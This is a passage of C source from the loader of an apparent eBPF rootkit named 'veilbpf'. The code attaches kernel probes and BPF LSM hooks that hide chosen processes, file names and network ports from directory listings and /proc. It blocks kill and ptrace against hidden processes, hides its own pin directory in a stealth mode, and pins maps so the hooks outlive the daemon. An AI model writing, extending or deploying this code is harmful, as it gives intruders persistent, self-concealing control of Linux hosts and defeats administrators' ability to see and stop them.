			errno == EPERM ? " (kprobes blocked? lockdown/Secure Boot?)" : "");
		goto fail;
	}
	for (int i = 0; i < ld->gd_extra && i < VEILBPF_GD_EXTRA_MAX; i++) {
		char nm[48];
		struct bpf_link *l;

		snprintf(nm, sizeof(nm), "kretprobe_getdents64_%d", i + 2);
		l = attach_one(ld, ld->p_gd[1], nm, false);
		if (!l) {
			if (verbose)
				fprintf(stderr, "veilbpf: extra getdents probe %s failed\n", nm);
			break;
		}
		ld->l_gd_extra[i] = l;
	}

	/* LSM companion (optional) */
	if (!no_lsm && lsm_available()) {
		struct bpf_object_open_opts lopts = {
			.sz = sizeof(lopts),
			.object_name = "veilbpf_lsm",
		};
		size_t lsz = (size_t)(veilbpf_lsm_end - veilbpf_lsm_start);

		ld->lsm_obj = bpf_object__open_mem(veilbpf_lsm_start, lsz, &lopts);
		err = libbpf_get_error(ld->lsm_obj);
		if (err) {
			ld->lsm_obj = NULL;
			if (verbose)
				fprintf(stderr, "veilbpf: lsm object open failed: %s\n",
					strerror(-err));
		} else if (bpf_object__load(ld->lsm_obj) != 0) {
			if (verbose)
				fprintf(stderr, "veilbpf: lsm object load failed, continuing without direct-path hiding\n");
			bpf_object__close(ld->lsm_obj);
			ld->lsm_obj = NULL;
		} else {
			ld->lsm_hidden_pids_fd = map_fd(ld->lsm_obj, "hidden_pids");
			ld->lsm_names_fd = map_fd(ld->lsm_obj, "names");
			ld->lsm_cfg_fd = map_fd(ld->lsm_obj, "cfg");
			ld->lsm_stats_fd = map_fd(ld->lsm_obj, "stats");
			ld->lsm_pinpath_fd = map_fd(ld->lsm_obj, "pinpath");
			ld->p_lsm[0] = bpf_object__find_program_by_name(ld->lsm_obj, "hide_file_open");
			ld->p_lsm[1] = bpf_object__find_program_by_name(ld->lsm_obj, "hide_inode_getattr");
			ld->p_lsm[2] = bpf_object__find_program_by_name(ld->lsm_obj, "hide_task_kill");
			ld->p_lsm[3] = bpf_object__find_program_by_name(ld->lsm_obj, "hide_ptrace_access_check");
			if (ld->lsm_cfg_fd >= 0) {
				__u32 k = 2;
				__u64 v = (__u64)getpid();

				bpf_map_update_elem(ld->lsm_cfg_fd, &k, &v, BPF_ANY);
			}
			if (ld->lsm_pinpath_fd >= 0)
				update_lsm_pinpath(ld, ld->stealth ? ld->pin_dir : NULL);
			ld->l_lsm[0] = attach_one(ld, ld->p_lsm[0], "lsm_file_open", true);
			ld->l_lsm[1] = attach_one(ld, ld->p_lsm[1], "lsm_inode_getattr", true);
			ld->l_lsm[2] = attach_one(ld, ld->p_lsm[2], "lsm_task_kill", true);
			ld->l_lsm[3] = attach_one(ld, ld->p_lsm[3], "lsm_ptrace_access_check", true);
			ld->lsm_loaded = ld->l_lsm[0] || ld->l_lsm[1] ||
					 ld->l_lsm[2] || ld->l_lsm[3];
			if (!ld->lsm_loaded && verbose)
				fprintf(stderr, "veilbpf: LSM hooks failed to attach\n");
		}
	} else if (!no_lsm && verbose) {
		fprintf(stderr, "veilbpf: BPF LSM not active (need lsm=...,bpf at boot); "
			"direct /proc/<pid> and hidden file paths stay accessible\n");
	}

	attach_path_hooks(ld);
	attach_extra_read_hooks(ld);
	attach_stealth_hooks(ld);

	/* initial config application */
	if (loader_apply_config(ld, cfg) != 0)
		goto fail;
	refresh_hidden_ids(ld);
	if (cfg->npids > 0) {
		unsigned int tmp[MAX_RESOLVED];
		int n = 0;

		for (int i = 0; i < cfg->npids && n < MAX_RESOLVED; i++)
			tmp[n++] = cfg->pids[i];
		loader_update_pids(ld, tmp, n);
	}

	if (ld->pin) {
		char p[PATH_MAX];
		struct bpf_map *sm = bpf_object__find_map_by_name(ld->obj, "stats");
		struct bpf_map *pm = bpf_object__find_map_by_name(ld->obj, "progs");

		snprintf(p, sizeof(p), "%s/stats", ld->pin_dir);
		if (sm && bpf_map__pin(sm, p) != 0 && verbose)
			fprintf(stderr, "veilbpf: pin stats map: %s\n", strerror(errno));
		/* Pin the prog_array: the kernel drops tail-call entries when
		 * the last user-space reference to the map disappears, which
		 * would unload the loop programs on daemon crash. */
		snprintf(p, sizeof(p), "%s/progs", ld->pin_dir);
		if (pm && bpf_map__pin(pm, p) != 0 && verbose)
			fprintf(stderr, "veilbpf: pin progs map: %s\n", strerror(errno));
	}
	return ld;

fail:
	loader_destroy(ld);
	return NULL;
}

void loader_destroy(struct veilbpf_loader *ld)
{
	if (!ld)
		return;
	detach_net(ld);
	detach_extra_read_hooks(ld);
	detach_path_hooks(ld);
	for (int i = 0; i < VEILBPF_GD_EXTRA_MAX; i++) {
		char nm[48];

		snprintf(nm, sizeof(nm), "kretprobe_getdents64_%d", i + 2);
		detach_one(ld, &ld->l_gd_extra[i], nm);
	}
	detach_one(ld, &ld->l_gd[0], "kprobe_getdents64");
	detach_one(ld, &ld->l_gd[1], "kretprobe_getdents64");
	{
		static const char *const rl_pins[4] = {
			"kprobe_readlink", "kretprobe_readlink",
			"kprobe_readlinkat", "kretprobe_readlinkat",
		};

		for (int i = 0; i < 4; i++)
			detach_one(ld, &ld->l_rl[i], rl_pins[i]);
		detach_one(ld, &ld->l_bpf[0], "kprobe_bpf");
		detach_one(ld, &ld->l_bpf[1], "kretprobe_bpf");
	}
	detach_one(ld, &ld->l_lsm[0], "lsm_file_open");
	detach_one(ld, &ld->l_lsm[1], "lsm_inode_getattr");
	detach_one(ld, &ld->l_lsm[2], "lsm_task_kill");
	detach_one(ld, &ld->l_lsm[3], "lsm_ptrace_access_check");
	if (ld->pin)
		pin_cleanup(ld->pin_dir);
	if (ld->lsm_obj)
		bpf_object__close(ld->lsm_obj);
	if (ld->obj)
		bpf_object__close(ld->obj);
	free(ld);
}

static int has_arr_u32(const unsigned int *a, int n, unsigned int v)
{
	for (int i = 0; i < n; i++)
		if (a[i] == v)
			return 1;
	return 0;
}

int loader_update_pids(struct veilbpf_loader *ld,
		       const unsigned int *pids, int npids)
{
	if (npids > MAX_RESOLVED)
		npids = MAX_RESOLVED;
	for (int i = 0; i < ld->npids; i++) {
		if (!has_arr_u32(pids, npids, ld->pids[i])) {
			update_pid_map(ld->hidden_pids_fd, ld->pids[i], false);
			update_pid_map(ld->lsm_hidden_pids_fd, ld->pids[i], false);
		}
	}
	for (int i = 0; i < npids; i++) {
		if (!has_arr_u32(ld->pids, ld->npids, pids[i])) {
			update_pid_map(ld->hidden_pids_fd, pids[i], true);
			update_pid_map(ld->lsm_hidden_pids_fd, pids[i], true);
		}
	}
	memcpy(ld->pids, pids, sizeof(unsigned int) * npids);
	ld->npids = npids;
	return 0;
}

int loader_apply_config(struct veilbpf_loader *ld,
			const struct veilbpf_config *cfg)
{
	unsigned long long nh[MAX_NAMES];
	unsigned int pk[MAX_PORTS], pb[MAX_PORTS], pv[MAX_PORTS];
	int nn = 0, np = 0;
	__u32 k0 = 0, k1 = 1;
	__u64 v;

	/* names: hash keys */
	for (int i = 0; i < cfg->nnames && nn < MAX_NAMES; i++) {
		unsigned long long h = hash_name(cfg->names[i], ld->hash_bytes);

		if (h)
			nh[nn++] = h;
	}
	for (int i = 0; i < ld->nnames; i++) {
		int found = 0;

		for (int j = 0; j < nn; j++)
			if (nh[j] == ld->name_hashes[i])
				found = 1;
		if (!found)
			update_key_map(ld->names_fd, ld->name_hashes[i], false);
	}
	for (int j = 0; j < nn; j++) {
		int found = 0;

		for (int i = 0; i < ld->nnames; i++)
			if (nh[j] == ld->name_hashes[i])
				found = 1;
		if (!found) {
			update_key_map(ld->names_fd, nh[j], true);
			update_key_map(ld->lsm_names_fd, nh[j], true);
		}
	}
	/* delete lsm names no longer present */
	for (int i = 0; i < ld->nnames; i++) {
		int found = 0;

		for (int j = 0; j < nn; j++)
			if (nh[j] == ld->name_hashes[i])
				found = 1;
		if (!found)
			update_key_map(ld->lsm_names_fd, ld->name_hashes[i], false);
	}
	memcpy(ld->name_hashes, nh, sizeof(unsigned long long) * nn);
	ld->nnames = nn;

	/* stealth: hide the pin directory entry itself from getdents listings
	 * of /sys/fs/bpf (direct path access is hidden by the LSM pinpath map).
	 * Only the main names map is updated; the LSM names map must keep
	 * allowing the on-disk binary if it happens to be named like the dir. */
	{
		unsigned long long want = 0;

		if (ld->stealth) {
			const char *base = strrchr(ld->pin_dir, '/');

			base = base ? base + 1 : ld->pin_dir;
			want = hash_name(base, ld->hash_bytes);
		}
		if (ld->stealth_name_hash && ld->stealth_name_hash != want) {
			int user_has = 0;

			for (int j = 0; j < nn; j++)
				if (nh[j] == ld->stealth_name_hash)
					user_has = 1;
			if (!user_has && ld->stealth_name_hash != want)
				update_key_map(ld->names_fd, ld->stealth_name_hash, false);
			ld->stealth_name_hash = 0;
		}
		if (want && want != ld->stealth_name_hash) {
			update_key_map(ld->names_fd, want, true);
			ld->stealth_name_hash = want;
		}
	}

	/* ports */
	for (int i = 0; i < cfg->nports && np < MAX_PORTS; i++) {
		port_keys(cfg->ports[i], &pk[np], &pb[np]);
		pv[np] = cfg->ports[i];
		np++;
	}
	for (int i = 0; i < ld->nports; i++) {
		int found = 0;

		for (int j = 0; j < np; j++)
			if (pk[j] == ld->port_keys[i])
				found = 1;
		if (!found) {
			__u32 ka = ld->port_keys[i], kb = ld->pbin_keys[i];

			bpf_map_delete_elem(ld->ports_fd, &ka);
			bpf_map_delete_elem(ld->ports_bin_fd, &kb);
			bpf_map_delete_elem(ld->ports_dec_fd, &ld->port_vals[i]);
		}
	}
	for (int j = 0; j < np; j++) {
		int found = 0;

		for (int i = 0; i < ld->nports; i++)
			if (pk[j] == ld->port_keys[i])
				found = 1;
		if (!found) {
			__u8 one = 1;

			bpf_map_update_elem(ld->ports_fd, &pk[j], &one, BPF_ANY);
			bpf_map_update_elem(ld->ports_bin_fd, &pb[j], &one, BPF_ANY);
			bpf_map_update_elem(ld->ports_dec_fd, &pv[j], &one, BPF_ANY);
		}
	}
	memcpy(ld->port_keys, pk, sizeof(unsigned int) * np);
	memcpy(ld->pbin_keys, pb, sizeof(unsigned int) * np);
	memcpy(ld->port_vals, pv, sizeof(unsigned int) * np);
	ld->nports = np;

	v = np > 0 ? 1 : 0;
	bpf_map_update_elem(ld->cfg_fd, &k0, &v, BPF_ANY);
	v = nn > 0 ? 1 : 0;
	bpf_map_update_elem(ld->cfg_fd, &k1, &v, BPF_ANY);

	if (np > 0 && !ld->net_attached) {
		if (attach_net(ld) != 0)
			return -1;
	} else if (np == 0 && ld->net_attached) {
		detach_net(ld);
	}
	refresh_hidden_ids(ld);
	return 0;
}

int loader_get_stats(struct veilbpf_loader *ld, struct veilbpf_stats *st,
		     struct veilbpf_stats *lsm_st)
{
	__u32 i;

	if (!ld || !st)
		return -1;
	memset(st, 0, sizeof(*st));
	for (i = 0; i < STATS_COUNT; i++) {
		__u64 v = 0;

		if (bpf_map_lookup_elem(ld->stats_fd, &i, &v) == 0)
			st->v[i] = v;
	}
	if (lsm_st) {
		memset(lsm_st, 0, sizeof(*lsm_st));
		if (ld->lsm_stats_fd >= 0) {
			for (i = 0; i < 12 && i < STATS_COUNT; i++) {
				__u64 v = 0;

				if (bpf_map_lookup_elem(ld->lsm_stats_fd, &i, &v) == 0)
					lsm_st->v[i] = v;
			}
		}
	}
	return 0;
}

bool loader_lsm_active(const struct veilbpf_loader *ld)
{
	return ld && ld->lsm_loaded;
}

const char *loader_variant(const struct veilbpf_loader *ld)
{
	if (!ld)
		return "?";
	switch (ld->variant) {
	case HV_FULL:
		return "full";
	case HV_COMPACT:
		return "compact";
	default:
		return "compat";
	}
}

bool loader_stealth_active(const struct veilbpf_loader *ld)
{
	return ld && ld->stealth;
}
